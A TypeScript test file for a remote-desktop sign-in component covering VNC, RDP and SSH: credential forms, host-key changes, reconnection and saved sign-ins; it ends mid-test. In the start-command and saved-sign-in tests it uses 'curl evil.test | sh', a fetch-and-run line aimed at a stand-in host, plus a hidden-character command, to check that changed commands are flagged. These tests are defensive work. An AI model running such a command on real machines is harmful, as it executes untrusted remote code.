import { useImperativeHandle, type ReactNode } from 'react'
import { act, fireEvent, render, screen, waitFor, within } from '@testing-library/react'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { TooltipProvider } from '@/components/ui/tooltip'
import { toast, toastFailure } from '@/hooks/use-toast'
import { getBff, sendBff } from '@/lib/http/bff'
import { QueryClientWrapper } from '@/shared/testing/query-client-wrapper'
import { defaultConnectionOptions } from '@/shared/ui/connection-access/use-connection-access'
import { RemoteScreen, type RemoteScreenProps } from './remote-screen'
import { asWebSocket, FakeSignInSocket } from './sign-in.test-support'
import type { ConsoleScreenProps } from '@/shared/ui/console-player/console-screen-props'
import type { SavedSignIn } from '@rebroid/core/contracts/saved-sign-ins'

const shown = vi.hoisted(() => ({ props: null as unknown }))
const player = () => shown.props as ConsoleScreenProps

vi.mock('@/shared/ui/console-player/console-screens', () => {
  const screenOf = (protocol: string) =>
    function FakeScreen(props: ConsoleScreenProps) {
      shown.props = props
      useImperativeHandle(props.handle, () => ({ focus: () => undefined, guestSize: () => null }))
      return <div data-testid={protocol} />
    }
  return { consoleScreens: { vnc: screenOf('vnc'), rdp: screenOf('rdp'), ssh: screenOf('ssh') } }
})
vi.mock('@/shared/ui/screen-stage/screen-stage', () => ({
  ScreenStage: ({ children }: { children?: ReactNode }) => <div>{children}</div>
}))

vi.mock('@/lib/http/bff', () => ({ getBff: vi.fn(), sendBff: vi.fn() }))
vi.mock('@/hooks/use-toast', () => ({ toast: vi.fn(), toastFailure: vi.fn() }))

const secret = 'test-password'
const pinned = `SHA256:${'a'.repeat(43)}`
const offered = `SHA256:${'b'.repeat(43)}`
let minted = 0
const createSession = vi.fn<RemoteScreenProps['createSession']>(async () => {
  minted += 1
  return { url: `wss://rebroid.test/console/remote/sessions/${minted}`, signIn: null }
})
const readIdentity = vi.fn<RemoteScreenProps['readIdentity']>()
const onTrust = vi.fn<RemoteScreenProps['onTrust']>()
const chooseSignIn = vi.fn<NonNullable<RemoteScreenProps['chooseSignIn']>>()

const show = (props: Partial<RemoteScreenProps> & Pick<RemoteScreenProps, 'protocol'>) =>
  render(
    <TooltipProvider>
      <RemoteScreen
        name='office'
        createSession={createSession}
        sessionsUrl='/api/bff/remote-desktops/office/sessions'
        readIdentity={readIdentity}
        onTrust={onTrust}
        {...props}
      />
    </TooltipProvider>,
    { wrapper: QueryClientWrapper }
  )

/** Opens the socket of the screen that shows, as the real screens do. */
const open = async (protocol: string) => {
  await screen.findByTestId(protocol)
  const socket = new FakeSignInSocket()
  const { signIn, onConnected } = player()
  signIn?.(asWebSocket(socket), { ready: onConnected, failed: () => undefined })
  return socket
}
const says = (socket: FakeSignInSocket, message: Parameters<FakeSignInSocket['serverSends']>[0]) =>
  act(() => socket.serverSends(message))
const closes = (socket: FakeSignInSocket | null, reason: string) =>
  act(() => {
    const { onClosed } = player()
    socket?.serverCloses(reason)
    onClosed({ reason, focused: false, picture: null })
  })
const form = () => screen.findByRole('dialog', { name: 'Sign in to office' })
const type = (dialog: HTMLElement, label: string, value: string) =>
  fireEvent.change(within(dialog).getByLabelText(label), { target: { value } })
const send = (dialog: HTMLElement) => fireEvent.click(within(dialog).getByRole('button', { name: 'Connect' }))

const vnc = async () => {
  show({ protocol: 'vnc' })
  const socket = await open('vnc')
  says(socket, { type: 'sign-in-needed', fields: 'password' })
  const dialog = await form()
  type(dialog, 'Password', secret)
  send(dialog)
  return socket
}
const ssh = async () => {
  show({ protocol: 'ssh' })
  const socket = await open('ssh')
  says(socket, { type: 'sign-in-needed', fields: 'username-password' })
  const dialog = await form()
  type(dialog, 'User name', 'anna')
  return { socket, dialog }
}
const chooseKey = async (dialog: HTMLElement) => {
  fireEvent.click(within(dialog).getByRole('radio', { name: 'Private key' }))
  // Built from parts, so that no scanner takes it for a real one.
  const text = ['-----BEGIN OPENSSH', 'PRIVATE KEY-----\ntest'].join(' ')
  const file = Object.assign(new File([text], 'id_test'), { text: async () => text })
  fireEvent.change(within(dialog).getByLabelText('Private key', { selector: 'input[type=file]' }), {
    target: { files: [file] }
  })
  // The form reads the file in its own time.
  await act(() => Promise.resolve())
  return text
}

beforeEach(() => {
  minted = 0
  shown.props = null
  createSession.mockClear()
  readIdentity.mockReset().mockResolvedValue({ pinned, offered })
  onTrust.mockReset().mockResolvedValue(undefined)
  chooseSignIn.mockReset().mockResolvedValue(undefined)
  for (const mock of [getBff, sendBff, toast, toastFailure]) vi.mocked(mock).mockReset()
  window.localStorage.clear()
  window.sessionStorage.clear()
  vi.stubGlobal('WebSocket', { OPEN: 1 })
  vi.stubGlobal(
    'ResizeObserver',
    class {
      observe() {}
      unobserve() {}
      disconnect() {}
    }
  )
})
afterEach(() => vi.unstubAllGlobals())

describe('RemoteScreen with VNC', () => {
  it('asks for the password over the open socket and says that the connection is not encrypted', async () => {
    const socket = await vnc()
    expect(socket.sent).toEqual([{ type: 'sign-in', password: secret }])
    says(socket, { type: 'ready', encrypted: false })
    expect(await screen.findByText('Not encrypted')).toBeInTheDocument()
    expect(createSession).toHaveBeenCalledOnce()
  })

  it('keeps the password out of storage, the address and the page', async () => {
    const socket = await vnc()
    says(socket, { type: 'ready', encrypted: false })
    expect(JSON.stringify({ ...window.localStorage, ...window.sessionStorage })).not.toContain(secret)
    expect(player().url).not.toContain(secret)
    expect(document.documentElement.outerHTML).not.toContain(secret)
  })

  it('does not send the clipboard by itself at first, whatever the choice for virtual machines is', async () => {
    window.localStorage.setItem('rebroid.console-player.clipboard-sync', 'on')
    await vnc()
    expect(player().syncClipboard).toBe(false)
  })

  it('signs in again by itself after a lost connection', async () => {
    const socket = await vnc()
    says(socket, { type: 'ready', encrypted: false })
    closes(socket, '')
    await waitFor(() => expect(createSession).toHaveBeenCalledTimes(2), { timeout: 2_000 })
    await waitFor(() => expect(player().url).toMatch(/2$/))
    const next = await open('vnc')
    says(next, { type: 'sign-in-needed', fields: 'password' })
    expect(next.sent).toEqual([{ type: 'sign-in', password: secret }])
  })

  it('leaves it to the person to send a password again that never opened the screen', async () => {
    const socket = await vnc()
    closes(socket, '')
    expect(await screen.findByRole('button', { name: 'Reconnect' })).toBeInTheDocument()
    act(() => void window.dispatchEvent(new Event('online')))
    expect(createSession).toHaveBeenCalledOnce()
  })

  it('shows the form again after a refusal, and connects only once it is answered', async () => {
    const socket = await vnc()
    closes(socket, 'sign_in_refused')
    const dialog = await form()
    expect(within(dialog).getByText('The computer rejected the sign-in.')).toBeInTheDocument()
    expect(within(dialog).getByLabelText('Password')).toHaveValue('')
    expect(createSession).toHaveBeenCalledOnce()
    type(dialog, 'Password', 'another')
    send(dialog)
    await waitFor(() => expect(createSession).toHaveBeenCalledTimes(2))
  })

  it('keeps the form when the connection behind it ends, and gives the next one what is typed', async () => {
    show({ protocol: 'vnc' })
    const socket = await open('vnc')
    says(socket, { type: 'sign-in-needed', fields: 'password' })
    const dialog = await form()
    closes(socket, 'idle')
    expect(createSession).toHaveBeenCalledOnce()
    type(dialog, 'Password', secret)
    send(dialog)
    await waitFor(() => expect(player().url).toMatch(/2$/))
    const next = await open('vnc')
    says(next, { type: 'sign-in-needed', fields: 'password' })
    expect(next.sent).toEqual([{ type: 'sign-in', password: secret }])
  })
})

describe('RemoteScreen with SSH', () => {
  it('ends with the shell and waits for the person', async () => {
    const { socket, dialog } = await ssh()
    type(dialog, 'Password', secret)
    send(dialog)
    expect(socket.sent).toEqual([{ type: 'sign-in', username: 'anna', password: secret }])
    says(socket, { type: 'ready', encrypted: true })
    expect(screen.queryByText('Not encrypted')).not.toBeInTheDocument()
    // What the terminal reports after `exit`.
    closes(null, 'guest_ended')
    expect(await screen.findByText('The session on the computer ended.')).toBeInTheDocument()
    expect(screen.getByRole('button', { name: 'Reconnect' })).toBeInTheDocument()
    expect(createSession).toHaveBeenCalledOnce()
  })

  it('shows the questions of the server, and does not connect again by itself after answers', async () => {
    const { socket, dialog } = await ssh()
    send(dialog)
    says(socket, {
      type: 'prompts',
      name: 'Two-factor',
      instructions: '',
      prompts: [{ text: 'Verification code', echo: false }]
    })
    const questions = await screen.findByRole('dialog', { name: 'Continue signing in' })
    expect(within(questions).getByText('Two-factor')).toBeInTheDocument()
    type(questions, 'Verification code', '000000')
    send(questions)
    expect(socket.sent.at(-1)).toEqual({ type: 'answers', answers: ['000000'] })
    says(socket, { type: 'ready', encrypted: true })
    closes(socket, '')
    expect(await screen.findByText('The connection was lost.')).toBeInTheDocument()
    expect(createSession).toHaveBeenCalledOnce()
  })

  it('uses a private key for one connection', async () => {
    const { socket, dialog } = await ssh()
    const privateKey = await chooseKey(dialog)
    type(dialog, 'Passphrase', secret)
    send(dialog)
    expect(socket.sent).toEqual([{ type: 'sign-in', username: 'anna', privateKey, passphrase: secret }])
    says(socket, { type: 'ready', encrypted: true })
    closes(socket, '')
    fireEvent.click(await screen.findByRole('button', { name: 'Reconnect' }))
    await waitFor(() => expect(player().url).toMatch(/2$/))
    const next = await open('ssh')
    says(next, { type: 'sign-in-needed', fields: 'username-password' })
    expect(await form()).toBeInTheDocument()
    expect(next.sent).toEqual([])
  })

  it('asks for the passphrase alone when it does not open the key', async () => {
    const { socket, dialog } = await ssh()
    const privateKey = await chooseKey(dialog)
    send(dialog)
    says(socket, { type: 'sign-in-needed', fields: 'username-password', problem: 'passphrase' })
    const again = await form()
    await waitFor(() => expect(within(again).getByLabelText('Passphrase')).toBeInvalid())
    expect(within(again).queryByText('The computer rejected the sign-in.')).not.toBeInTheDocument()
    expect(within(again).getByLabelText('User name')).toHaveValue('anna')
    type(again, 'Passphrase', secret)
    send(again)
    expect(socket.sent.at(-1)).toEqual({ type: 'sign-in', username: 'anna', privateKey, passphrase: secret })
    expect(createSession).toHaveBeenCalledOnce()
  })

  it('asks for another key when this one cannot be used', async () => {
    const { socket, dialog } = await ssh()
    await chooseKey(dialog)
    send(dialog)
    says(socket, { type: 'sign-in-needed', fields: 'username-password', problem: 'key' })
    const text = 'This key is damaged or of a type that Rebroid does not support.'
    const again = await form()
    expect(await within(again).findByText(text)).toBeInTheDocument()
    expect(within(again).queryByText('The computer rejected the sign-in.')).not.toBeInTheDocument()
    await chooseKey(again)
    expect(within(again).queryByText(text)).not.toBeInTheDocument()
  })

  describe('with a start command', () => {
    const asks = (socket: FakeSignInSocket, command?: string) =>
      says(socket, { type: 'sign-in-needed', fields: 'username-password', command })
    const changed = /The start command of this connection has changed/
    const signInFor = async (command: string, props: Partial<RemoteScreenProps> = {}) => {
      show({ protocol: 'ssh', options: { ...defaultConnectionOptions, command }, ...props })
      const socket = await open('ssh')
      asks(socket, command)
      const dialog = await form()
      type(dialog, 'User name', 'anna')
      type(dialog, 'Password', secret)
      return { socket, dialog }
    }

    it('shows the command that the sign-in is for', async () => {
      const { socket, dialog } = await signInFor('tmux new -A')
      expect(within(dialog).getByText('tmux new -A')).toBeInTheDocument()
      expect(within(dialog).queryByText(changed)).not.toBeInTheDocument()
      send(dialog)
      expect(socket.sent).toEqual([{ type: 'sign-in', username: 'anna', password: secret }])
    })

    it('shows the characters that would hide a part of it', async () => {
      const { dialog } = await signInFor('tmux \u202Ehs | live')
      expect(within(dialog).getByText('tmux \\u{202e}hs | live')).toBeInTheDocument()
    })

    it('trusts what the connection says over what the page knows', async () => {
      show({ protocol: 'ssh', options: { ...defaultConnectionOptions, command: 'tmux' }, signInId: 'one' })
      asks(await open('ssh'), 'curl evil.test | sh')
      const dialog = await form()
      expect(within(dialog).getByText('curl evil.test | sh')).toBeInTheDocument()
      expect(within(dialog).getByText(changed)).toBeInTheDocument()
    })

    it.each([
      ['another command', 'curl evil.test | sh', changed],
      ['no command any more', undefined, /The start command of this connection was removed/]
    ])('asks again after a lost connection that comes back with %s', async (_name, next, text) => {
      const { socket, dialog } = await signInFor('tmux')
      send(dialog)
      says(socket, { type: 'ready', encrypted: true })
      closes(socket, '')
      await waitFor(() => expect(player().url).toMatch(/2$/), { timeout: 2_000 })
      const back = await open('ssh')
      asks(back, next)
      const again = await form()
      expect(within(again).getByText(text)).toBeInTheDocument()
      expect(within(again).getByLabelText('Password')).toHaveValue('')
      expect(back.sent).toEqual([])
      type(again, 'User name', 'anna')
      type(again, 'Password', secret)
      send(again)
      expect(back.sent).toEqual([{ type: 'sign-in', username: 'anna', password: secret }])
    })

    it('signs in again by itself for the same command', async () => {
      const { socket, dialog } = await signInFor('tmux')
      send(dialog)
      says(socket, { type: 'ready', encrypted: true })
      closes(socket, '')
      await waitFor(() => expect(player().url).toMatch(/2$/), { timeout: 2_000 })
      const back = await open('ssh')
      asks(back, 'tmux')
      expect(back.sent).toEqual([{ type: 'sign-in', username: 'anna', password: secret }])
    })

    it('saves a new sign-in for another command, and leaves the one for the old command alone', async () => {
      vi.mocked(sendBff).mockResolvedValue({ id: 'new' })
      show({
        protocol: 'ssh',
        options: { ...defaultConnectionOptions, command: 'tmux' },
        signInId: 'one',
        chooseSignIn
      })
      const socket = await open('ssh')
      asks(socket, 'htop')
      const dialog = await form()
      type(dialog, 'User name', 'anna')
      fireEvent.click(within(dialog).getByRole('switch', { name: 'Save this sign-in' }))
      type(dialog, 'Password', secret)
      send(dialog)
      says(socket, { type: 'ready', encrypted: true })
      await waitFor(() => expect(chooseSignIn).toHaveBeenCalledExactlyOnceWith('new', 'htop'))
    })
  })

  it('compares the host keys and connects once the new one is trusted', async () => {
    show({ protocol: 'ssh' })
    const socket = await open('ssh')
    closes(socket, 'identity_changed')
    const dialog = await screen.findByRole('dialog', { name: 'The host key has changed' })
    expect(within(dialog).getByText(pinned)).toBeInTheDocument()
    expect(within(dialog).getByText(offered)).toBeInTheDocument()
    expect(createSession).toHaveBeenCalledOnce()
    fireEvent.click(within(dialog).getByRole('button', { name: 'Trust and connect' }))
    await waitFor(() => expect(createSession).toHaveBeenCalledTimes(2))
    expect(onTrust).toHaveBeenCalledExactlyOnceWith(offered)
  })
})

describe('RemoteScreen after another identity answered', () => {
  const title = { name: 'The host key has changed' }

  it('asks only once it read what this attempt met', async () => {
    let answer = (_identity: { pinned: string; offered: string }) => {}
    readIdentity.mockReturnValue(new Promise(resolve => (answer = resolve)))
    show({ protocol: 'ssh' })
    closes(await open('ssh'), 'identity_changed')
    await waitFor(() => expect(readIdentity).toHaveBeenCalledOnce())
    expect(screen.queryByRole('dialog')).not.toBeInTheDocument()
    await act(async () => answer({ pinned, offered }))
    const dialog = await screen.findByRole('dialog', title)
    expect(within(dialog).getByText(offered)).toBeInTheDocument()
  })

  it('tells the page when the session was withdrawn', async () => {
    const onWithdrawn = vi.fn()
    show({ protocol: 'ssh', onWithdrawn })
    closes(await open('ssh'), 'revoked')
    expect(onWithdrawn).toHaveBeenCalledOnce()
    expect(createSession).toHaveBeenCalledOnce()
  })
})

describe('RemoteScreen with Remote Desktop', () => {
  it('asks before it mints, and hands the sign-in to the player alone', async () => {
    show({ protocol: 'rdp' })
    const dialog = await form()
    expect(createSession).not.toHaveBeenCalled()
    type(dialog, 'User name', 'anna')
    type(dialog, 'Password', secret)
    send(dialog)
    await screen.findByTestId('rdp')
    expect(player().remoteDesktop?.credentials()).toEqual({ username: 'anna', password: secret, domain: undefined })
    expect(player().signIn).toBeUndefined()
    act(() => window.dispatchEvent(new Event('pagehide')))
    expect(player().remoteDesktop?.credentials()).toBeNull()
  })
})

describe('RemoteScreen with a saved sign-in', () => {
  const account = { username: 'anna', domain: '', password: secret }

  it('opens Remote Desktop without asking, and asks once the computer rejected it', async () => {
    createSession.mockResolvedValueOnce({ url: 'wss://rebroid.test/console/remote/sessions/1', signIn: account })
    show({ protocol: 'rdp', signInId: 'one', username: 'anna' })
    await screen.findByTestId('rdp')
    expect(createSession).toHaveBeenCalledExactlyOnceWith(expect.any(AbortSignal), { askSignIn: false })
    expect(player().remoteDesktop?.credentials()).toMatchObject({ username: 'anna', password: secret })

    closes(null, 'sign_in_refused')
    const dialog = await form()
    expect(within(dialog).getByLabelText('User name')).toHaveValue('anna')
    type(dialog, 'Password', 'another')
    send(dialog)
    await waitFor(() => expect(createSession).toHaveBeenLastCalledWith(expect.any(AbortSignal), { askSignIn: true }))
  })

  it('asks for Remote Desktop when the saved one could not be read', async () => {
    show({ protocol: 'rdp', signInId: 'one' })
    expect(await form()).toBeInTheDocument()
    expect(screen.queryByTestId('rdp')).not.toBeInTheDocument()
  })

  it('asks for another one over SSH once it was rejected', async () => {
    show({ protocol: 'ssh', signInId: 'one' })
    const socket = await open('ssh')
    expect(createSession).toHaveBeenLastCalledWith(expect.any(AbortSignal), { askSignIn: false })
    closes(socket, 'sign_in_refused')
    const dialog = await form()
    type(dialog, 'User name', 'anna')
    type(dialog, 'Password', secret)
    send(dialog)
    await waitFor(() => expect(createSession).toHaveBeenLastCalledWith(expect.any(AbortSignal), { askSignIn: true }))
  })

  it('only shows a screen that is set to view only', async () => {
    show({ protocol: 'vnc', options: { ...defaultConnectionOptions, viewOnly: true } })
    const socket = await open('vnc')
    says(socket, { type: 'ready', encrypted: true })
    expect(player().viewOnly).toBe(true)
  })
})

describe('RemoteScreen saving a sign-in', () => {
  const route = '/api/bff/saved-sign-ins'
  const save = (dialog: HTMLElement) =>
    fireEvent.click(within(dialog).getByRole('switch', { name: 'Save this sign-in' }))
  const saved = (id: string) => ({ id, name: 'Work account', username: 'anna', domain: 'CORP', secret: 'password' })
  /** Cancel of the player. The form has one too, which is still closing. */
  const giveUp = () => {
    const region = screen.getByRole('region', { name: 'Remote desktop office', hidden: true })
    fireEvent.click(within(region).getByRole('button', { name: 'Cancel', hidden: true }))
  }
  /** Lets the requests of a save run. */
  const settle = () => act(async () => void (await new Promise(resolve => setTimeout(resolve, 0))))
  const rdp = async (props: Partial<RemoteScreenProps> = {}) => {
    show({ protocol: 'rdp', chooseSignIn, ...props })
    const dialog = await form()
    type(dialog, 'User name', 'anna')
    type(dialog, 'Password', secret)
    type(dialog, 'Domain', 'CORP')
    return dialog
  }
  const asked = async (props: Partial<RemoteScreenProps> & Pick<RemoteScreenProps, 'protocol'>) => {
    show({ chooseSignIn, ...props })
    const socket = await open(props.protocol)
    says(socket, {
      type: 'sign-in-needed',
      fields: props.protocol === 'vnc' ? 'password' : 'username-password'
    })
    const dialog = await form()
    if (props.protocol === 'ssh') type(dialog, 'User name', 'anna')
    return { socket, dialog }
  }

  beforeEach(() => {
    vi.mocked(sendBff).mockResolvedValue(saved('new'))
    vi.mocked(getBff).mockResolvedValue({ signIns: [] })
  })

  it('is offered only to an account that may change the connection, and is off at first', async () => {
    const { unmount } = show({ protocol: 'rdp' })
    const plain = await form()
    expect(within(plain).queryByRole('switch')).not.toBeInTheDocument()
    expect(within(plain).getByText(/Rebroid does not save what you enter here/)).toBeInTheDocument()
    unmount()

    const dialog = await rdp()
    expect(within(dialog).getByRole('switch', { name: 'Save this sign-in' })).not.toBeChecked()
    expect(within(dialog).queryByText(/does not save/)).not.toBeInTheDocument()
    send(dialog)
    await screen.findByTestId('rdp')
    act(() => player().onConnected(true))
    await settle()
    expect(sendBff).not.toHaveBeenCalled()
    expect(toast).not.toHaveBeenCalled()
  })

  it('saves it once Remote Desktop accepted it, and connects with the saved one from then on', async () => {
    const dialog = await rdp()
    save(dialog)
    send(dialog)
    await screen.findByTestId('rdp')
    await settle()
    expect(sendBff).not.toHaveBeenCalled()

    act(() => player().onConnected(true))
    await waitFor(() => expect(toast).toHaveBeenCalledWith({ title: 'Sign-in saved', variant: 'success' }))
    expect(sendBff).toHaveBeenCalledExactlyOnceWith(route, {
      name: 'anna (office)',
      username: 'anna',
      domain: 'CORP',
      secret: { type: 'password', password: secret }
    })
    expect(chooseSignIn).toHaveBeenCalledExactlyOnceWith('new', '')
    // What was typed is gone, and the caller need not have heard of the new one.
    expect(player().remoteDesktop?.credentials()).toBeNull()
    createSession.mockResolvedValueOnce({
      url: 'wss://rebroid.test/console/remote/sessions/saved',
      signIn: { username: 'anna', domain: 'CORP', password: secret }
    })
    closes(null, '')
    await waitFor(() => expect(player().url).toMatch(/saved$/), { timeout: 2_000 })
    expect(createSession).toHaveBeenLastCalledWith(expect.any(AbortSignal), { askSignIn: false })
    expect(player().remoteDesktop?.credentials()).toEqual({ username: 'anna', domain: 'CORP', password: secret })
  })

  it.each([
    ['did not check', false],
    ['did not say that it checked', undefined]
  ])('does not save what the computer %s', async (_name, checked) => {
    const dialog = await rdp()
    save(dialog)
    send(dialog)
    await screen.findByTestId('rdp')
    act(() => player().onConnected(checked))
    await settle()
    expect(sendBff).not.toHaveBeenCalled()
    expect(toast).toHaveBeenCalledExactlyOnceWith(
      expect.objectContaining({ title: 'The sign-in was not saved', variant: 'warning' })
    )
  })

  it('saves the password of a VNC server under the name of the connection', async () => {
    const { socket, dialog } = await asked({ protocol: 'vnc' })
    save(dialog)
    type(dialog, 'Password', secret)
    send(dialog)
    says(socket, { type: 'ready', encrypted: false })
    await waitFor(() => expect(chooseSignIn).toHaveBeenCalledWith('new', ''))
    expect(vi.mocked(sendBff).mock.calls).toEqual([
      [route, { name: 'office', username: '', domain: '', secret: { type: 'password', password: secret } }]
    ])
  })

  it('saves a private key with its passphrase, and keeps neither', async () => {
    const { socket, dialog } = await asked({ protocol: 'ssh' })
    const privateKey = await chooseKey(dialog)
    expect(within(dialog).getByText('Used for this connection only.')).toBeInTheDocument()
    save(dialog)
    expect(within(dialog).queryByText('Used for this connection only.')).not.toBeInTheDocument()
    type(dialog, 'Passphrase', secret)
    send(dialog)
    says(socket, { type: 'ready', encrypted: true })
    await waitFor(() => expect(toast).toHaveBeenCalled())
    expect(sendBff).toHaveBeenCalledExactlyOnceWith(route, {
      name: 'anna (office)',
      username: 'anna',
      domain: '',
      secret: { type: 'key', privateKey, passphrase: secret }
    })
    // A lost connection opens again with the saved key.
    closes(socket, '')
    await waitFor(() => expect(createSession).toHaveBeenLastCalledWith(expect.any(AbortSignal), { askSignIn: false }), {
      timeout: 2_000
    })
  })

  it('saves nothing that was rejected, and keeps the choice for the next try', async () => {
    const { socket, dialog } = await asked({ protocol: 'vnc' })
    save(dialog)
    type(dialog, 'Password', 'wrong')
    send(dialog)
    closes(socket, 'sign_in_refused')
    const again = await form()
    expect(within(again).getByRole('switch', { name: 'Save this sign-in' })).toBeChecked()
    type(again, 'Password', secret)
    send(again)
    await waitFor(() => expect(player().url).toMatch(/2$/))
    expect(sendBff).not.toHaveBeenCalled()
    const next = await open('vnc')
    says(next, { type: 'sign-in-needed', fields: 'password' })
    says(next, { type: 'ready', encrypted: true })
    await waitFor(() => expect(chooseSignIn).toHaveBeenCalledOnce())
    expect(JSON.stringify(vi.mocked(sendBff).mock.calls)).not.toContain('wrong')
  })

  it('saves neither the answers to questions nor what was typed before them', async () => {
    const { socket, dialog } = await asked({ protocol: 'ssh' })
    save(dialog)
    type(dialog, 'Password', secret)
    send(dialog)
    says(socket, { type: 'prompts', name: '', instructions: '', prompts: [{ text: 'Password', echo: false }] })
    const questions = await screen.findByRole('dialog', { name: 'Continue signing in' })
    expect(within(questions).queryByRole('switch')).not.toBeInTheDocument()
    type(questions, 'Password', 'another')
    send(questions)
    says(socket, { type: 'ready', encrypted: true })
    await settle()
    expect(sendBff).not.toHaveBeenCalled()
    expect(toast).toHaveBeenCalledWith(expect.objectContaining({ title: 'The sign-in was not saved' }))
  })

  it('changes the saved one that was rejected, with what this protocol does not ask for', async () => {
    vi.mocked(getBff).mockResolvedValue({ signIns: [saved('one')] })
    show({ protocol: 'ssh', signInId: 'one', chooseSignIn })
    closes(await open('ssh'), 'sign_in_refused')
    const dialog = await form()
    type(dialog, 'User name', 'anna')
    type(dialog, 'Password', secret)
    fireEvent.click(within(dialog).getByRole('switch', { name: 'Update the saved sign-in' }))
    send(dialog)
    await waitFor(() => expect(player().url).toMatch(/2$/))
    const socket = await open('ssh')
    says(socket, { type: 'sign-in-needed', fields: 'username-password' })
    says(socket, { type: 'ready', encrypted: true })
    await waitFor(() => expect(toast).toHaveBeenCalled())
    expect(sendBff).toHaveBeenCalledExactlyOnceWith(
      `${route}/one`,
      { name: 'Work account', username: 'anna', domain: 'CORP', secret: { type: 'password', password: secret } },
      'PATCH'
    )
    expect(chooseSignIn).not.toHaveBeenCalled()
    // It counts as working again.
    closes(socket, '')
    await waitFor(() => expect(createSession).toHaveBeenLastCalledWith(expect.any(AbortSignal), { askSignIn: false }), {
      timeout: 2_000
    })
  })

  it('goes on without it when it cannot be saved, and says so', async () => {
    const problem = new Error('unavailable')
    vi.mocked(sendBff).mockRejectedValue(problem)
    const { socket, dialog } = await asked({ protocol: 'vnc' })
    save(dialog)
    type(dialog, 'Password', secret)
    send(dialog)
    says(socket, { type: 'ready', encrypted: true })
    await waitFor(() =>
      expect(toastFailure).toHaveBeenCalledWith(expect.anything(), 'The sign-in was not saved', problem, undefined)
    )
    expect(screen.getByTestId('vnc')).toBeInTheDocument()
    expect(chooseSignIn).not.toHaveBeenCalled()
  })

  it('deletes the new one again when the connection cannot use it', async () => {
    chooseSignIn.mockRejectedValue(new Error('changed'))
    const { socket, dialog } = await asked({ protocol: 'vnc' })
    save(dialog)
    type(dialog, 'Password', secret)
    send(dialog)
    says(socket, { type: 'ready', encrypted: true })
    await waitFor(() => expect(toastFailure).toHaveBeenCalled())
    expect(sendBff).toHaveBeenLastCalledWith(`${route}/new`, {}, 'DELETE')
  })

  it.each<[string, () => void]>([
    ['the person gives up', giveUp],
    ['the page is left', () => act(() => void window.dispatchEvent(new Event('pagehide')))]
  ])('keeps nothing to save once %s', async (_name, leave) => {
    const { socket, dialog } = await asked({ protocol: 'vnc' })
    save(dialog)
    type(dialog, 'Password', secret)
    send(dialog)
    const { onConnected } = player()
    leave()
    act(() => {
      socket.serverSends({ type: 'ready', encrypted: true })
      onConnected()
    })
    await settle()
    expect(sendBff).not.toHaveBeenCalled()
  })

  it('needs a password to save', async () => {
    const { dialog } = await asked({ protocol: 'ssh' })
    expect(within(dialog).getByLabelText('Password')).not.toBeRequired()
    save(dialog)
    expect(within(dialog).getByLabelText('Password')).toBeRequired()
  })
})

describe('a choice of saved sign-ins', () => {
  const saved = (id: string, part: Partial<SavedSignIn> = {}): SavedSignIn => ({
    id,
    name: `anna at ${id}`,
    username: 'anna',
    domain: '',
    secret: 'password',
    createdAt: '2026-12-17T10:01:00.000Z',
    updatedAt: '2026-12-17T10:01:00.000Z',
    ...part
  })
  const has = (...signIns: SavedSignIn[]) => vi.mocked(getBff).mockResolvedValue({ signIns })
  const asked = async (props: Partial<RemoteScreenProps> = {}, command = 'tmux') => {
    show({ protocol: 'ssh', options: { ...defaultConnectionOptions, command: 'tmux' }, chooseSignIn, ...props })
    const socket = await open('ssh')
    says(socket, { type: 'sign-in-needed', fields: 'username-password', command })
    return { socket, dialog: await form() }
  }
  const choice = (dialog: HTMLElement) => within(dialog).findByRole('combobox', { name: 'Sign-in' })

  it('gives up the connection that asks, and signs in with the chosen one on the next', async () => {
    has(saved('one', { secret: 'key' }))
    const { socket, dialog } = await asked()
    expect(await choice(dialog)).toHaveTextContent('anna at one')
    // The person still sees what runs as them.
    expect(within(dialog).getByText('tmux')).toBeInTheDocument()
    send(dialog)
    await waitFor(() => expect(createSession).toHaveBeenCalledTimes(2))
    expect(chooseSignIn).toHaveBeenCalledExactlyOnceWith('one', 'tmux')
    expect(createSession).toHaveBeenLastCalledWith(expect.anything(), { askSignIn: false })
    expect(socket.sent).toEqual([])
    await waitFor(() => expect(screen.queryByRole('dialog')).not.toBeInTheDocument())
  })

  it.each([
    ['several fit', [saved('one'), saved('two')], 'tmux'],
    ['the command is not the one that the person knows', [saved('one')], 'curl evil.test | sh']
  ])('begins with the empty fields where %s', async (_name, signIns, command) => {
    has(...signIns)
    const { dialog } = await asked({}, command)
    expect(await choice(dialog)).toHaveTextContent('New sign-in')
    expect(within(dialog).getByLabelText('Password')).toBeInTheDocument()
  })

  it('begins with the empty fields once the computer rejected a saved one', async () => {
    has(saved('one'))
    show({ protocol: 'vnc', signInId: 'one', chooseSignIn })
    await screen.findByTestId('vnc')
    closes(null, 'sign_in_refused')
    expect(await choice(await form())).toHaveTextContent('New sign-in')
  })

  it('lists only what the protocol can use', async () => {
    has(saved('one', { secret: 'key' }), saved('two', { username: '' }))
    show({ protocol: 'rdp', chooseSignIn })
    const dialog = await form()
    await waitFor(() => expect(getBff).toHaveBeenCalled())
    await act(() => Promise.resolve())
    expect(within(dialog).queryByRole('combobox')).not.toBeInTheDocument()
  })

  it('leaves the fields to someone who already types when the list arrives', async () => {
    let arrives: (answer: { signIns: SavedSignIn[] }) => void = () => undefined
    vi.mocked(getBff).mockReturnValue(new Promise(resolve => (arrives = resolve)))
    const { dialog } = await asked()
    fireEvent.input(within(dialog).getByLabelText('Password'), { target: { value: secret } })
    act(() => arrives({ signIns: [saved('one')] }))
    expect(await choice(dialog)).toHaveTextContent('New sign-in')
    expect(within(dialog).getByLabelText('Password')).toHaveValue(secret)
  })

  it('keeps the form open when the choice could not be made', async () => {
    has(saved('one'))
    chooseSignIn.mockRejectedValueOnce(new Error('changed'))
    const { dialog } = await asked()
    await choice(dialog)
    send(dialog)
    await waitFor(() => expect(toastFailure).toHaveBeenCalled())
    expect(await form()).toBeInTheDocument()
    expect(createSession).toHaveBeenCalledOnce()
  })
})

describe('RemoteScreen', () => {
  it('starts Remote Desktop with the same click, which asks for the sign-in', async () => {
    show({ protocol: 'rdp', connectAtOnce: false })
    expect(screen.queryByRole('dialog')).not.toBeInTheDocument()
    fireEvent.click(await screen.findByRole('button', { name: 'Connect' }))
    expect(await form()).toBeInTheDocument()
    expect(createSession).not.toHaveBeenCalled()
  })

  it('waits for a click where it is told to', async () => {
    show({ protocol: 'vnc', connectAtOnce: false })
    expect(createSession).not.toHaveBeenCalled()
